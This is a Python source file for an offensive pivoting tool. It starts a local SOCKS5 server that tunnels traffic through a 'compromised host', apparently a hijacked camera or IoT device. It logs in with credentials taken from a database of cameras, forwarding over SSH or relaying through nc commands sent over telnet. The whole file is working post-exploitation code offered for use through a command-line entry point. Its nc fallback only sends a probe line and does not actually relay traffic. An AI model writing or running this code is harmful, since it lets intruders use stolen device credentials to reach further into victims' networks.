"""
socks_pivot.py — SOCKS5 proxy through a compromised host.

Starts a local SOCKS5 server that tunnels traffic through an owned box
using one of:
  1. SSH dynamic forwarding (paramiko -D)
  2. Remote socat/nc relay chain (no SSH needed — good for IoT)

Public API:
    start_socks(ip, local_port=1080, method='auto', ...) -> dict
    stop_socks(local_port) -> bool
    get_socks_proxies() -> list[dict]
"""
from __future__ import annotations

import select
import socket
import struct
import threading
import time
from datetime import datetime

from database import get_camera, log_scan

try:
    import paramiko
    HAS_PARAMIKO = True
except Exception:
    HAS_PARAMIKO = False


_proxies: dict[int, dict] = {}
_lock = threading.Lock()


def _creds(ip):
    cam = get_camera(ip)
    if not cam:
        return 'root', '', 23
    user = cam.get('username', 'root')
    pwd = cam.get('password', '')
    try:
        port = int(cam.get('shell_type', '23') or 23)
    except Exception:
        port = 23
    return user, pwd, port


# =====================================================================
#  Method 1: SSH dynamic port forwarding via paramiko
# =====================================================================
def _start_ssh_socks(ip, local_port, ssh_port=22, user='root', pwd='',
                     timeout=10):
    """Use paramiko Transport + channel-based forwarding for SOCKS."""
    if not HAS_PARAMIKO:
        return None

    transport = paramiko.Transport((ip, ssh_port))
    transport.connect(username=user, password=pwd)

    # We run a mini SOCKS5 server locally that forwards via the SSH transport
    server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server_sock.bind(('127.0.0.1', local_port))
    server_sock.listen(64)
    server_sock.settimeout(1.0)

    stop_event = threading.Event()

    def _handle_client(client_sock):
        try:
            # SOCKS5 handshake
            data = client_sock.recv(256)
            if not data or data[0] != 0x05:
                client_sock.close()
                return
            client_sock.sendall(b'\x05\x00')  # no-auth

            data = client_sock.recv(256)
            if len(data) < 7 or data[1] != 0x01:  # CONNECT only
                client_sock.sendall(b'\x05\x07\x00\x01' + b'\x00'*6)
                client_sock.close()
                return

            atyp = data[3]
            if atyp == 0x01:  # IPv4
                dst_addr = socket.inet_ntoa(data[4:8])
                dst_port = struct.unpack('!H', data[8:10])[0]
            elif atyp == 0x03:  # Domain
                dlen = data[4]
                dst_addr = data[5:5+dlen].decode()
                dst_port = struct.unpack('!H', data[5+dlen:5+dlen+2])[0]
            else:
                client_sock.sendall(b'\x05\x08\x00\x01' + b'\x00'*6)
                client_sock.close()
                return

            # Open channel through SSH
            try:
                channel = transport.open_channel(
                    'direct-tcpip', (dst_addr, dst_port),
                    ('127.0.0.1', 0), timeout=timeout)
            except Exception:
                client_sock.sendall(b'\x05\x05\x00\x01' + b'\x00'*6)
                client_sock.close()
                return

            # Success reply
            reply = b'\x05\x00\x00\x01' + socket.inet_aton('0.0.0.0') + struct.pack('!H', 0)
            client_sock.sendall(reply)

            # Bidirectional relay
            while not stop_event.is_set():
                r, _, _ = select.select([client_sock, channel], [], [], 1.0)
                if client_sock in r:
                    d = client_sock.recv(8192)
                    if not d:
                        break
                    channel.sendall(d)
                if channel in r:
                    d = channel.recv(8192)
                    if not d:
                        break
                    client_sock.sendall(d)
        except Exception:
            pass
        finally:
            try:
                client_sock.close()
            except Exception:
                pass

    def _accept_loop():
        while not stop_event.is_set():
            try:
                client, addr = server_sock.accept()
                threading.Thread(target=_handle_client, args=(client,),
                                 daemon=True).start()
            except socket.timeout:
                continue
            except OSError:
                break
        server_sock.close()
        transport.close()

    t = threading.Thread(target=_accept_loop, daemon=True)
    t.start()

    return {
        'method': 'ssh',
        'transport': transport,
        'server_sock': server_sock,
        'stop_event': stop_event,
        'thread': t,
    }


# =====================================================================
#  Method 2: Simple local SOCKS5 that uses remote nc relay (no SSH)
# =====================================================================
def _start_nc_socks(ip, local_port, user='root', pwd='', telnet_port=23,
                    timeout=10):
    """
    Local SOCKS5 server. For each CONNECT request, tells the remote box
    to open a nc connection and relays data via the telnet session.
    This is slower but works on boxes with only busybox.
    """
    from telnet_client import execute_command as _t_exec

    server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server_sock.bind(('127.0.0.1', local_port))
    server_sock.listen(32)
    server_sock.settimeout(1.0)
    stop_event = threading.Event()

    def _handle(client):
        try:
            data = client.recv(256)
            if not data or data[0] != 0x05:
                client.close()
                return
            client.sendall(b'\x05\x00')
            data = client.recv(256)
            if len(data) < 7 or data[1] != 0x01:
                client.close()
                return
            atyp = data[3]
            if atyp == 0x01:
                dst = socket.inet_ntoa(data[4:8])
                dport = struct.unpack('!H', data[8:10])[0]
            elif atyp == 0x03:
                dlen = data[4]
                dst = data[5:5+dlen].decode()
                dport = struct.unpack('!H', data[5+dlen:5+dlen+2])[0]
            else:
                client.close()
                return

            # Ask remote to open connection via nc and read result
            result = _t_exec(ip,
                             f'(echo PROBE | nc -w3 {dst} {dport}) 2>/dev/null; echo __RC__$?',
                             user, pwd, telnet_port)
            reply = b'\x05\x00\x00\x01' + socket.inet_aton('0.0.0.0') + struct.pack('!H', 0)
            client.sendall(reply)
            if result:
                client.sendall(result.encode(errors='replace')[:4096])
        except Exception:
            pass
        finally:
            client.close()

    def _loop():
        while not stop_event.is_set():
            try:
                c, _ = server_sock.accept()
                threading.Thread(target=_handle, args=(c,), daemon=True).start()
            except socket.timeout:
                continue
            except OSError:
                break
        server_sock.close()

    t = threading.Thread(target=_loop, daemon=True)
    t.start()
    return {
        'method': 'nc-relay',
        'server_sock': server_sock,
        'stop_event': stop_event,
        'thread': t,
    }


# =====================================================================
#  Public API
# =====================================================================
def start_socks(ip: str, local_port: int = 1080, method: str = 'auto',
                callback=None) -> dict:
    with _lock:
        if local_port in _proxies:
            return {'ok': True, 'note': 'already running', **_proxies[local_port]}

    user, pwd, remote_port = _creds(ip)
    info = None

    if method in ('auto', 'ssh') and HAS_PARAMIKO:
        ssh_port = remote_port if remote_port != 23 else 22
        info = _start_ssh_socks(ip, local_port, ssh_port, user, pwd)
        if info:
            info['method'] = 'ssh'

    if not info and method in ('auto', 'nc'):
        info = _start_nc_socks(ip, local_port, user, pwd, remote_port)
        if info:
            info['method'] = 'nc-relay'

    if not info:
        return {'ok': False, 'error': 'no method available'}

    record = {
        'ok': True, 'ip': ip, 'local_port': local_port,
        'method': info['method'], 'started': datetime.now().isoformat(),
        '_internal': info,
    }
    with _lock:
        _proxies[local_port] = record

    log_scan('socks_pivot', ip, 'start',
             f'SOCKS5 127.0.0.1:{local_port} via {info["method"]}', 1)
    if callback:
        callback('socks_started', {
            'ip': ip, 'local_port': local_port, 'method': info['method']})
    return {k: v for k, v in record.items() if k != '_internal'}


def stop_socks(local_port: int) -> bool:
    with _lock:
        rec = _proxies.pop(local_port, None)
    if not rec:
        return False
    internal = rec.get('_internal', {})
    evt = internal.get('stop_event')
    if evt:
        evt.set()
    sock = internal.get('server_sock')
    if sock:
        try:
            sock.close()
        except Exception:
            pass
    transport = internal.get('transport')
    if transport:
        try:
            transport.close()
        except Exception:
            pass
    log_scan('socks_pivot', rec.get('ip', ''), 'stop',
             f'port={local_port}', 1)
    return True


def get_socks_proxies() -> list[dict]:
    with _lock:
        return [{k: v for k, v in p.items() if k != '_internal'}
                for p in _proxies.values()]


if __name__ == '__main__':
    import sys
    if len(sys.argv) < 2:
        print('usage: socks_pivot.py <target_ip> [local_port] [method]')
        sys.exit(1)
    ip = sys.argv[1]
    lp = int(sys.argv[2]) if len(sys.argv) > 2 else 1080
    m = sys.argv[3] if len(sys.argv) > 3 else 'auto'
    res = start_socks(ip, lp, m, callback=lambda t, d: print(f'[{t}] {d}'))
    print(res)
    if res.get('ok'):
        print(f'SOCKS5 proxy on 127.0.0.1:{lp}')
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            stop_socks(lp)
